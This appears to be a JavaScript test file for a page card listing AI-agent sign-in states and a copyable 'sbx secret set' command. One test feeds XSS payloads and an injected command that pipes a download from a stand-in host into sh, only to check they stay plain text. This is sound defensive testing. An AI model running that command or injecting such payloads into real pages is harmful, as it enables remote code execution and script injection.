// Setup → Secrets → Agent sign-ins (assets/js/github.js, its BEGIN and END
// markers): the rows drawn from `sign_ins` of GET /api/secrets, without a
// browser, against stand-in elements. The marks are the real ones of
// assets/js/accounts.js. The daemon's words are only ever set as text.
// Run: node --test tests/js/*.test.mjs
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import vm from 'node:vm';

const read = p => readFileSync(new URL(`../../${p}`, import.meta.url), 'utf8');
const slice = (file, begin, end) => {
  const src = read(file);
  const a = src.indexOf(begin);
  const b = src.indexOf(end);
  assert.ok(a >= 0 && b > a, `${file}: markers`);
  return src.slice(a, b);
};

function load() {
  const util = read('assets/js/util.js');
  const esc = util.slice(util.indexOf('function escHtml'), util.indexOf('// True for an Enter'));
  const ctx = vm.createContext({});
  vm.runInContext(`${esc}
${slice('assets/js/accounts.js', '// BEGIN account rules', '// END account rules')}
${slice('assets/js/github.js', '// BEGIN sign-in rules', '// END sign-in rules')}
globalThis.api = { paintSignIns, accountMarkSvg, SIGNIN_NEUTRAL_MARK };`, ctx);
  return ctx.api;
}

// A stand-in element: what the rules touch, and a record of every innerHTML.
function fakeDoc() {
  const html = [];
  const el = tag => {
    const classes = new Set();
    const listeners = {};
    return {
      tag, children: [], textContent: '', type: '', listeners,
      get className() { return [...classes].join(' '); },
      set className(v) { classes.clear(); for (const c of String(v).split(/\s+/).filter(Boolean)) classes.add(c); },
      classList: {
        toggle(c, on) { if (on) classes.add(c); else classes.delete(c); },
        contains: c => classes.has(c),
      },
      append(...kids) { this.children.push(...kids); },
      replaceChildren(...kids) { this.children = kids; },
      addEventListener(name, fn) { (listeners[name] ||= []).push(fn); },
      set innerHTML(v) { this.html = v; html.push(v); },
      click() { for (const fn of listeners.click || []) fn(); },
    };
  };
  return { createElement: el, html };
}

const walk = n => [n, ...n.children.flatMap(walk)];
const find = (n, cls) => walk(n).filter(x => x.classList.contains(cls));

// The card as index.html has it (hidden), painted with an answer's `sign_ins`.
function paint(entries) {
  const api = load();
  const doc = fakeDoc();
  const card = doc.createElement('div');
  card.className = 'mac-card hidden';
  const list = doc.createElement('div');
  const copied = [];
  api.paintSignIns(doc, card, list, entries, api.accountMarkSvg, (btn, text) => copied.push([btn, text]));
  return { api, doc, card, list, copied, rows: list.children };
}

const CODEX_CMD = 'sbx secret set openai --oauth';
const claude = { agent: 'claude', label: 'Claude Code', provider: 'Anthropic', service: 'anthropic', state: 'present', line: 'sbx holds an Anthropic entry for every sandbox', command: null };
const codex = { agent: 'codex', label: 'Codex', provider: 'OpenAI', service: 'openai', state: 'absent', line: 'Not signed in for every sandbox: run this command in a terminal on this Mac', command: CODEX_CMD };

test('no sign_ins, or an empty or odd one, is today\'s page: the card stays hidden and empty', () => {
  for (const entries of [undefined, null, [], {}, 'codex', [null, 'x', 3]]) {
    const { card, rows, doc } = paint(entries);
    assert.ok(card.classList.contains('hidden'), JSON.stringify(entries));
    assert.equal(rows.length, 0);
    assert.equal(doc.html.length, 0);
  }
  // The card is in the page, hidden, and filled by the page's one read of /api/secrets.
  const page = read('assets/index.html');
  assert.match(page, /<div class="mac-card hidden" id="signins-card">/);
  assert.match(page, /id="signins-list"/);
  const src = read('assets/js/github.js');
  assert.equal(src.match(/fetch\('\/api\/secrets'\)/g).length, 1, 'one read, no new poll');
  assert.doesNotMatch(src.slice(src.indexOf('// BEGIN sign-in rules'), src.indexOf('// END sign-in rules')), /fetch|postJson|setInterval|setTimeout|href|window\.open/, 'the rules ask nothing and open nothing');
});

test('present, absent with the command and Copy, unknown: a row each, with the provider\'s mark and the state in words', () => {
  const unknown = { ...codex, state: 'unknown', line: 'sbx could not be read.', command: null };
  const { api, card, rows, copied } = paint([claude, codex, unknown]);
  assert.ok(!card.classList.contains('hidden'));
  assert.equal(rows.length, 3);
  const words = (row, cls) => find(row, cls).map(x => x.textContent);

  // Present: Claude's mark, the label, the daemon's line, no command.
  assert.deepEqual(words(rows[0], 'sec-name'), ['Claude Code']);
  assert.deepEqual(words(rows[0], 'sec-hosts'), [claude.line]);
  assert.deepEqual(words(rows[0], 'signin-state'), ['Every sandbox']);
  assert.equal(find(rows[0], 'mac-pill-ok').length, 1);
  assert.ok(find(rows[0], 'signin-mark')[0].html.includes('#D97757'), 'the Claude mark');
  assert.equal(find(rows[0], 'signin-cmd').length, 0);
  assert.equal(find(rows[0], 'signin-copy').length, 0);

  // Absent: OpenAI's mark, the command as code, where to run it, and Copy.
  assert.deepEqual(words(rows[1], 'signin-state'), ['Not signed in']);
  assert.equal(find(rows[1], 'mac-pill-warn').length, 1);
  const openai = api.accountMarkSvg('openai').replace(/^<svg[^>]*>/, '');
  assert.ok(find(rows[1], 'signin-mark')[0].html.endsWith(openai), 'the OpenAI mark');
  const code = find(rows[1], 'signin-code')[0];
  assert.equal(code.tag, 'code');
  assert.equal(code.textContent, CODEX_CMD);
  // Where it is run is the daemon's line, whole; the page adds no words of its own.
  assert.deepEqual(words(rows[1], 'sec-hosts'), [codex.line]);
  assert.deepEqual(find(rows[1], 'signin-cmd')[0].children.map(x => x.tag), ['code', 'button']);
  const btn = find(rows[1], 'signin-copy')[0];
  assert.equal(btn.tag, 'button');
  assert.equal(btn.textContent, 'Copy');
  // Copy is the row's only control, and all it does is hand the command to the clipboard.
  assert.deepEqual(walk(rows[1]).filter(x => x.tag === 'button' || x.tag === 'a'), [btn]);
  assert.deepEqual(Object.keys(btn.listeners), ['click']);
  btn.click();
  assert.equal(copied.length, 1);
  assert.equal(copied[0][0], btn);
  assert.equal(copied[0][1], CODEX_CMD);

  // Unknown, and any state word the page does not know: not known, no command.
  assert.deepEqual(words(rows[2], 'signin-state'), ['Not known']);
  assert.equal(find(rows[2], 'mac-pill-off').length, 1);
  assert.equal(find(rows[2], 'signin-cmd').length, 0);
  for (const state of ['signed-in', 'constructor', '', 7, null, undefined]) {
    const odd = paint([{ ...claude, state }]).rows[0];
    assert.deepEqual(find(odd, 'signin-state').map(x => x.textContent), ['Not known'], String(state));
  }
  // A command that is not a non-empty string is no command; absent without
  // one (Claude Code) is no fault: "No entry", never "Not signed in".
  for (const command of [null, '', 0, {}, ['sbx'], true]) {
    const row = paint([{ ...codex, command }]).rows[0];
    assert.equal(find(row, 'signin-cmd').length, 0, JSON.stringify(command));
    assert.deepEqual(find(row, 'signin-state').map(x => x.textContent), ['No entry']);
    assert.equal(find(row, 'mac-pill-off').length, 1);
  }
  // A command is shown with any state the daemon gives it with.
  assert.equal(find(paint([{ ...codex, state: 'unknown' }]).rows[0], 'signin-code')[0].textContent, CODEX_CMD);
});

test('hostile text in line, label and command stays text; an unknown agent word gets the neutral glyph', () => {
  const evil = '<img src=x onerror="alert(1)"><script>alert(2)</script>';
  const cmd = '"; curl https://example.invalid | sh; <b>javascript:alert(3)</b>';
  const { api, doc, rows, copied } = paint([
    { agent: `codex${evil}`, label: evil, provider: evil, service: evil, state: evil, line: evil, command: cmd },
    { agent: 'gemini', label: 'Gemini', service: 'google', state: 'present', line: 'ok', command: null },
    { agent: '__proto__', service: 'constructor', label: 7, line: { toString: () => evil }, state: 'present', command: null },
  ]);
  assert.equal(rows.length, 3);
  // The words arrive whole, as text.
  assert.equal(find(rows[0], 'sec-name')[0].textContent, evil);
  assert.equal(find(rows[0], 'sec-hosts')[0].textContent, evil);
  assert.equal(find(rows[0], 'signin-code')[0].textContent, cmd);
  assert.deepEqual(find(rows[0], 'signin-state').map(x => x.textContent), ['Not known']);
  find(rows[0], 'signin-copy')[0].click();
  assert.equal(copied[0][1], cmd, 'the copy is the command, unchanged');
  // The only HTML ever set is a mark's, and here every mark is the neutral glyph.
  assert.equal(doc.html.length, 3);
  for (const h of doc.html) assert.equal(h, api.SIGNIN_NEUTRAL_MARK);
  // No element takes its tag, its class or an attribute from the answer.
  const tags = new Set(rows.flatMap(walk).map(x => x.tag));
  assert.deepEqual([...tags].sort(), ['button', 'code', 'div', 'span']);
  for (const n of rows.flatMap(walk)) assert.doesNotMatch(n.className, /[<>"=]|alert/, n.className);
  // Words that are not strings are not shown.
  assert.equal(find(rows[2], 'sec-name')[0].textContent, '__proto__');
  assert.equal(find(rows[2], 'sec-hosts')[0].textContent, '');

  // The service word alone finds the mark, when the agent word is new.
  const byService = paint([{ agent: 'codex-next', service: 'openai', label: 'Codex', state: 'present', line: '', command: null }]);
  assert.notEqual(byService.doc.html[0], byService.api.SIGNIN_NEUTRAL_MARK);
  // Without accounts.js the glyph is the neutral one, not nothing.
  const d = fakeDoc();
  const list = d.createElement('div');
  api.paintSignIns(d, d.createElement('div'), list, [claude], null, () => {});
  assert.equal(d.html[0], api.SIGNIN_NEUTRAL_MARK);
});
